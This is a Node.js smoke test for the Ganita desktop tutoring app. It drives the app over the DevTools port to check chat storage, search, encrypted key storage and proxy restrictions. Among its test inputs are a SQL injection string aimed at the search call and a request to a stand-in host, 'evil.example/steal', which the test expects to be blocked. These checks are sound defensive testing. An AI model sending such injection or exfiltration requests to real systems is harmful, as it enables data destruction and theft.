// End-to-end smoke test of the desktop app (Debug build) through the WebView2 DevTools port.
// Uses a throw-away data folder, floating mode (no screen docking), and no real API keys.
// Run: node tests/desktop/smoke.mjs
import { spawn, execSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const here = path.dirname(fileURLToPath(import.meta.url));
const exe = path.join(here, '../../src/Ganita/bin/Debug/net8.0-windows/Ganita.exe');
const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'ganita-test-'));
fs.writeFileSync(path.join(dataDir, 'window.json'), JSON.stringify({ mode: 'float', floatLeft: 40, floatTop: 40, floatWidth: 420, floatHeight: 700 }));
const PORT = 9333;
const sleep = ms => new Promise(r => setTimeout(r, ms));
let pass = 0, fail = 0;
const ok = (cond, name, extra = '') => { if (cond) { pass++; console.log('  ✔ ' + name); } else { fail++; console.log('  ✖ ' + name + ' ' + extra); } };

const app = spawn(exe, [], { env: { ...process.env, GANITA_DATA_DIR: dataDir, GANITA_DEBUG_PORT: String(PORT) }, stdio: 'ignore' });
let ws, seq = 0;
const pending = new Map();
async function connect() {
  for (let i = 0; i < 60; i++) {
    try {
      const list = await (await fetch(`http://127.0.0.1:${PORT}/json`)).json();
      const page = list.find(t => t.url.startsWith('https://ganita.local/'));
      if (page) {
        ws = new WebSocket(page.webSocketDebuggerUrl);
        await new Promise((res, rej) => { ws.onopen = res; ws.onerror = rej; });
        ws.onmessage = ev => { const m = JSON.parse(ev.data); const p = pending.get(m.id); if (p) { pending.delete(m.id); p(m); } };
        return;
      }
    } catch { /* not up yet */ }
    await sleep(250);
  }
  throw new Error('DevTools port not reachable');
}
function cdp(method, params) { const id = ++seq; ws.send(JSON.stringify({ id, method, params })); return new Promise(r => pending.set(id, r)); }
async function ev(expr) {
  const r = await cdp('Runtime.evaluate', { expression: `(async () => { ${expr} })()`, awaitPromise: true, returnByValue: true });
  if (r.result.exceptionDetails) throw new Error(r.result.exceptionDetails.exception?.description || JSON.stringify(r.result.exceptionDetails));
  return r.result.result.value;
}

try {
  const t0 = Date.now();
  await connect();
  // wait for app init
  for (let i = 0; i < 40 && !(await ev('return !!(window.Ganita && Ganita.app && document.getElementById("greeting").textContent)')); i++) await sleep(100);
  console.log('Desktop smoke test (data: ' + dataDir + ')');
  ok(await ev('return Ganita.host.desktop'), 'runs inside the desktop host');
  ok((await ev('return document.title')).includes('Ganita'), 'window title has Ganita branding');
  const greet = await ev('return document.getElementById("greeting").textContent');
  ok(greet.length > 3, 'welcome greeting shown: "' + greet + '"', `(${Date.now() - t0} ms after launch)`);
  ok(await ev('return document.querySelectorAll("#chips .chip").length') === 4, '4 starter chips');

  // key/value round trip (SQLite, debounced)
  ok(await ev('await Ganita.host.call("kvSet",{key:"t",value:{a:[1,2]}}); return JSON.stringify(await Ganita.host.call("kvGet",{key:"t"}))') === '{"a":[1,2]}', 'kv round trip');

  // chats + lazy loading
  const paging = await ev(`
    const h = Ganita.host; const chat = {id:'c1', title:'Quadratics practice', topic:'Algebra', mode:'tutor', created:Date.now(), updated:Date.now()};
    await h.call('createChat',{chat});
    for (let i = 0; i < 60; i++) await h.call('addMessage',{msg:{chatId:'c1', role: i%2?'assistant':'user', content:'message number '+i+(i===7?' discriminant zebra':''), created:Date.now()}});
    const last = await h.call('getMessages',{chatId:'c1', limit:50});
    const older = await h.call('getMessages',{chatId:'c1', beforeId:last[0].id, limit:50});
    const all = await h.call('getMessages',{chatId:'c1'});
    return {n:last.length, first:last[0].content, lastc:last[49].content, older:older.length, all:all.length};`);
  ok(paging.n === 50 && paging.first === 'message number 10' && paging.lastc === 'message number 59', 'latest 50 messages first, in order');
  ok(paging.older === 10 && paging.all === 60, 'older page and full history');

  const search = await ev('return await Ganita.host.call("search",{q:"zebr"})');
  ok(search.length === 1 && search[0].chatId === 'c1' && /zebra/.test(search[0].snippet), 'FTS5 prefix search with snippet', JSON.stringify(search));
  const tsearch = await ev('return await Ganita.host.call("search",{q:"Quadratics"})');
  ok(tsearch.length === 1, 'title search');
  ok((await ev('return (await Ganita.host.call("search",{q:"\\"); DROP TABLE chats; --"})).length')) === 0, 'search input is sanitised');

  await ev('await Ganita.host.call("updateChat",{id:"c1", fields:{title:"Renamed"}})');
  ok((await ev('return (await Ganita.host.call("listChats",{}))[0].title')) === 'Renamed', 'rename chat');
  await ev('await Ganita.host.call("deleteChat",{id:"c1"})');
  ok((await ev('return (await Ganita.host.call("getMessages",{chatId:"c1"})).length')) === 0, 'delete chat removes messages');
  ok((await ev('return (await Ganita.host.call("search",{q:"zebra"})).length')) === 0, 'deleted messages leave the search index');

  // DPAPI key storage
  await ev('await Ganita.host.call("setKey",{providerId:"testprov", key:"sk-SECRET-123456"})');
  ok((await ev('return (await Ganita.host.call("keyStatus",{})).testprov')) === true, 'key saved');
  const keyFile = fs.readFileSync(path.join(dataDir, 'keys.dat'));
  ok(!keyFile.toString('latin1').includes('SECRET'), 'key file is encrypted (no plaintext)');
  ok(!(await ev('return JSON.stringify(localStorage)')).includes('SECRET'), 'key never reaches the web page storage');
  await ev('await Ganita.host.call("setKey",{providerId:"testprov", key:""})');
  ok((await ev('return !!(await Ganita.host.call("keyStatus",{})).testprov')) === false, 'key cleared');

  // proxy refuses URLs outside the provider base URL (protects keys)
  const blocked = await ev('return await Ganita.host.transport.send({provider:{id:"gemini"}, url:"https://evil.example/steal", method:"POST", body:{}, stream:false})');
  ok(blocked.status === 400 && /Blocked/.test(blocked.text), 'proxy blocks foreign URLs');

  // with no keys: a clear "add a key" answer, quickly, no hang
  const noKey = await ev(`const t=performance.now(); try { await Ganita.router.run({messages:[{role:'user',content:'hi'}]}); return 'no error'; } catch(e) { return e.name+':'+Math.round(performance.now()-t); }`);
  ok(/^AllFailedError:\d+$/.test(noKey) && +noKey.split(':')[1] < 500, 'no keys -> immediate AllFailedError', noKey);

  // greetings: recent list persisted in SQLite, never > 10, never repeats across 25 welcome renders
  const g = await ev(`const seen=[]; for (let i=0;i<25;i++){ await Ganita.app.showWelcome(); await new Promise(r=>setTimeout(r,20)); seen.push(document.getElementById('greeting').textContent); }
    await new Promise(r=>setTimeout(r,400)); const rec = await Ganita.host.call('kvGet',{key:'greet.recent'}); return {seen, rec};`);
  let repeat = false;
  for (let i = 0; i < g.seen.length; i++) if (g.seen.slice(Math.max(0, i - 10), i).includes(g.seen[i])) repeat = true;
  ok(!repeat, 'no greeting repeats within 10 (live app)');
  ok(Array.isArray(g.rec) && g.rec.length === 10, 'last-10 greetings persisted in SQLite');

  // offline: welcome still instant even with navigator.onLine=false
  const offline = await ev(`Object.defineProperty(navigator,'onLine',{get:()=>false,configurable:true}); const t=performance.now(); await Ganita.app.showWelcome(); return performance.now()-t;`);
  ok(offline < 300, 'welcome renders offline without waiting (' + Math.round(offline) + ' ms)');

  // memory snapshot of the whole app (host + WebView2 processes)
  await sleep(1500);
  const mem = execSync('powershell -NoProfile -ExecutionPolicy Bypass -File "' + path.join(here, '../../tools/measure-ram.ps1') + '"', { timeout: 60000 }).toString().split(String.fromCharCode(10)).filter(l => l.includes('TOTAL')).join('').trim();
  console.log('  ℹ memory (Debug build, just used, not idle): ' + mem);
} catch (e) {
  fail++; console.log('  ✖ ' + e.message);
} finally {
  try { ws && ws.close(); } catch { }
  app.kill();
  await sleep(800);
  try { fs.rmSync(dataDir, { recursive: true, force: true }); } catch { }
  console.log(`\n${pass} passed, ${fail} failed`);
  process.exit(fail ? 1 : 0);
}
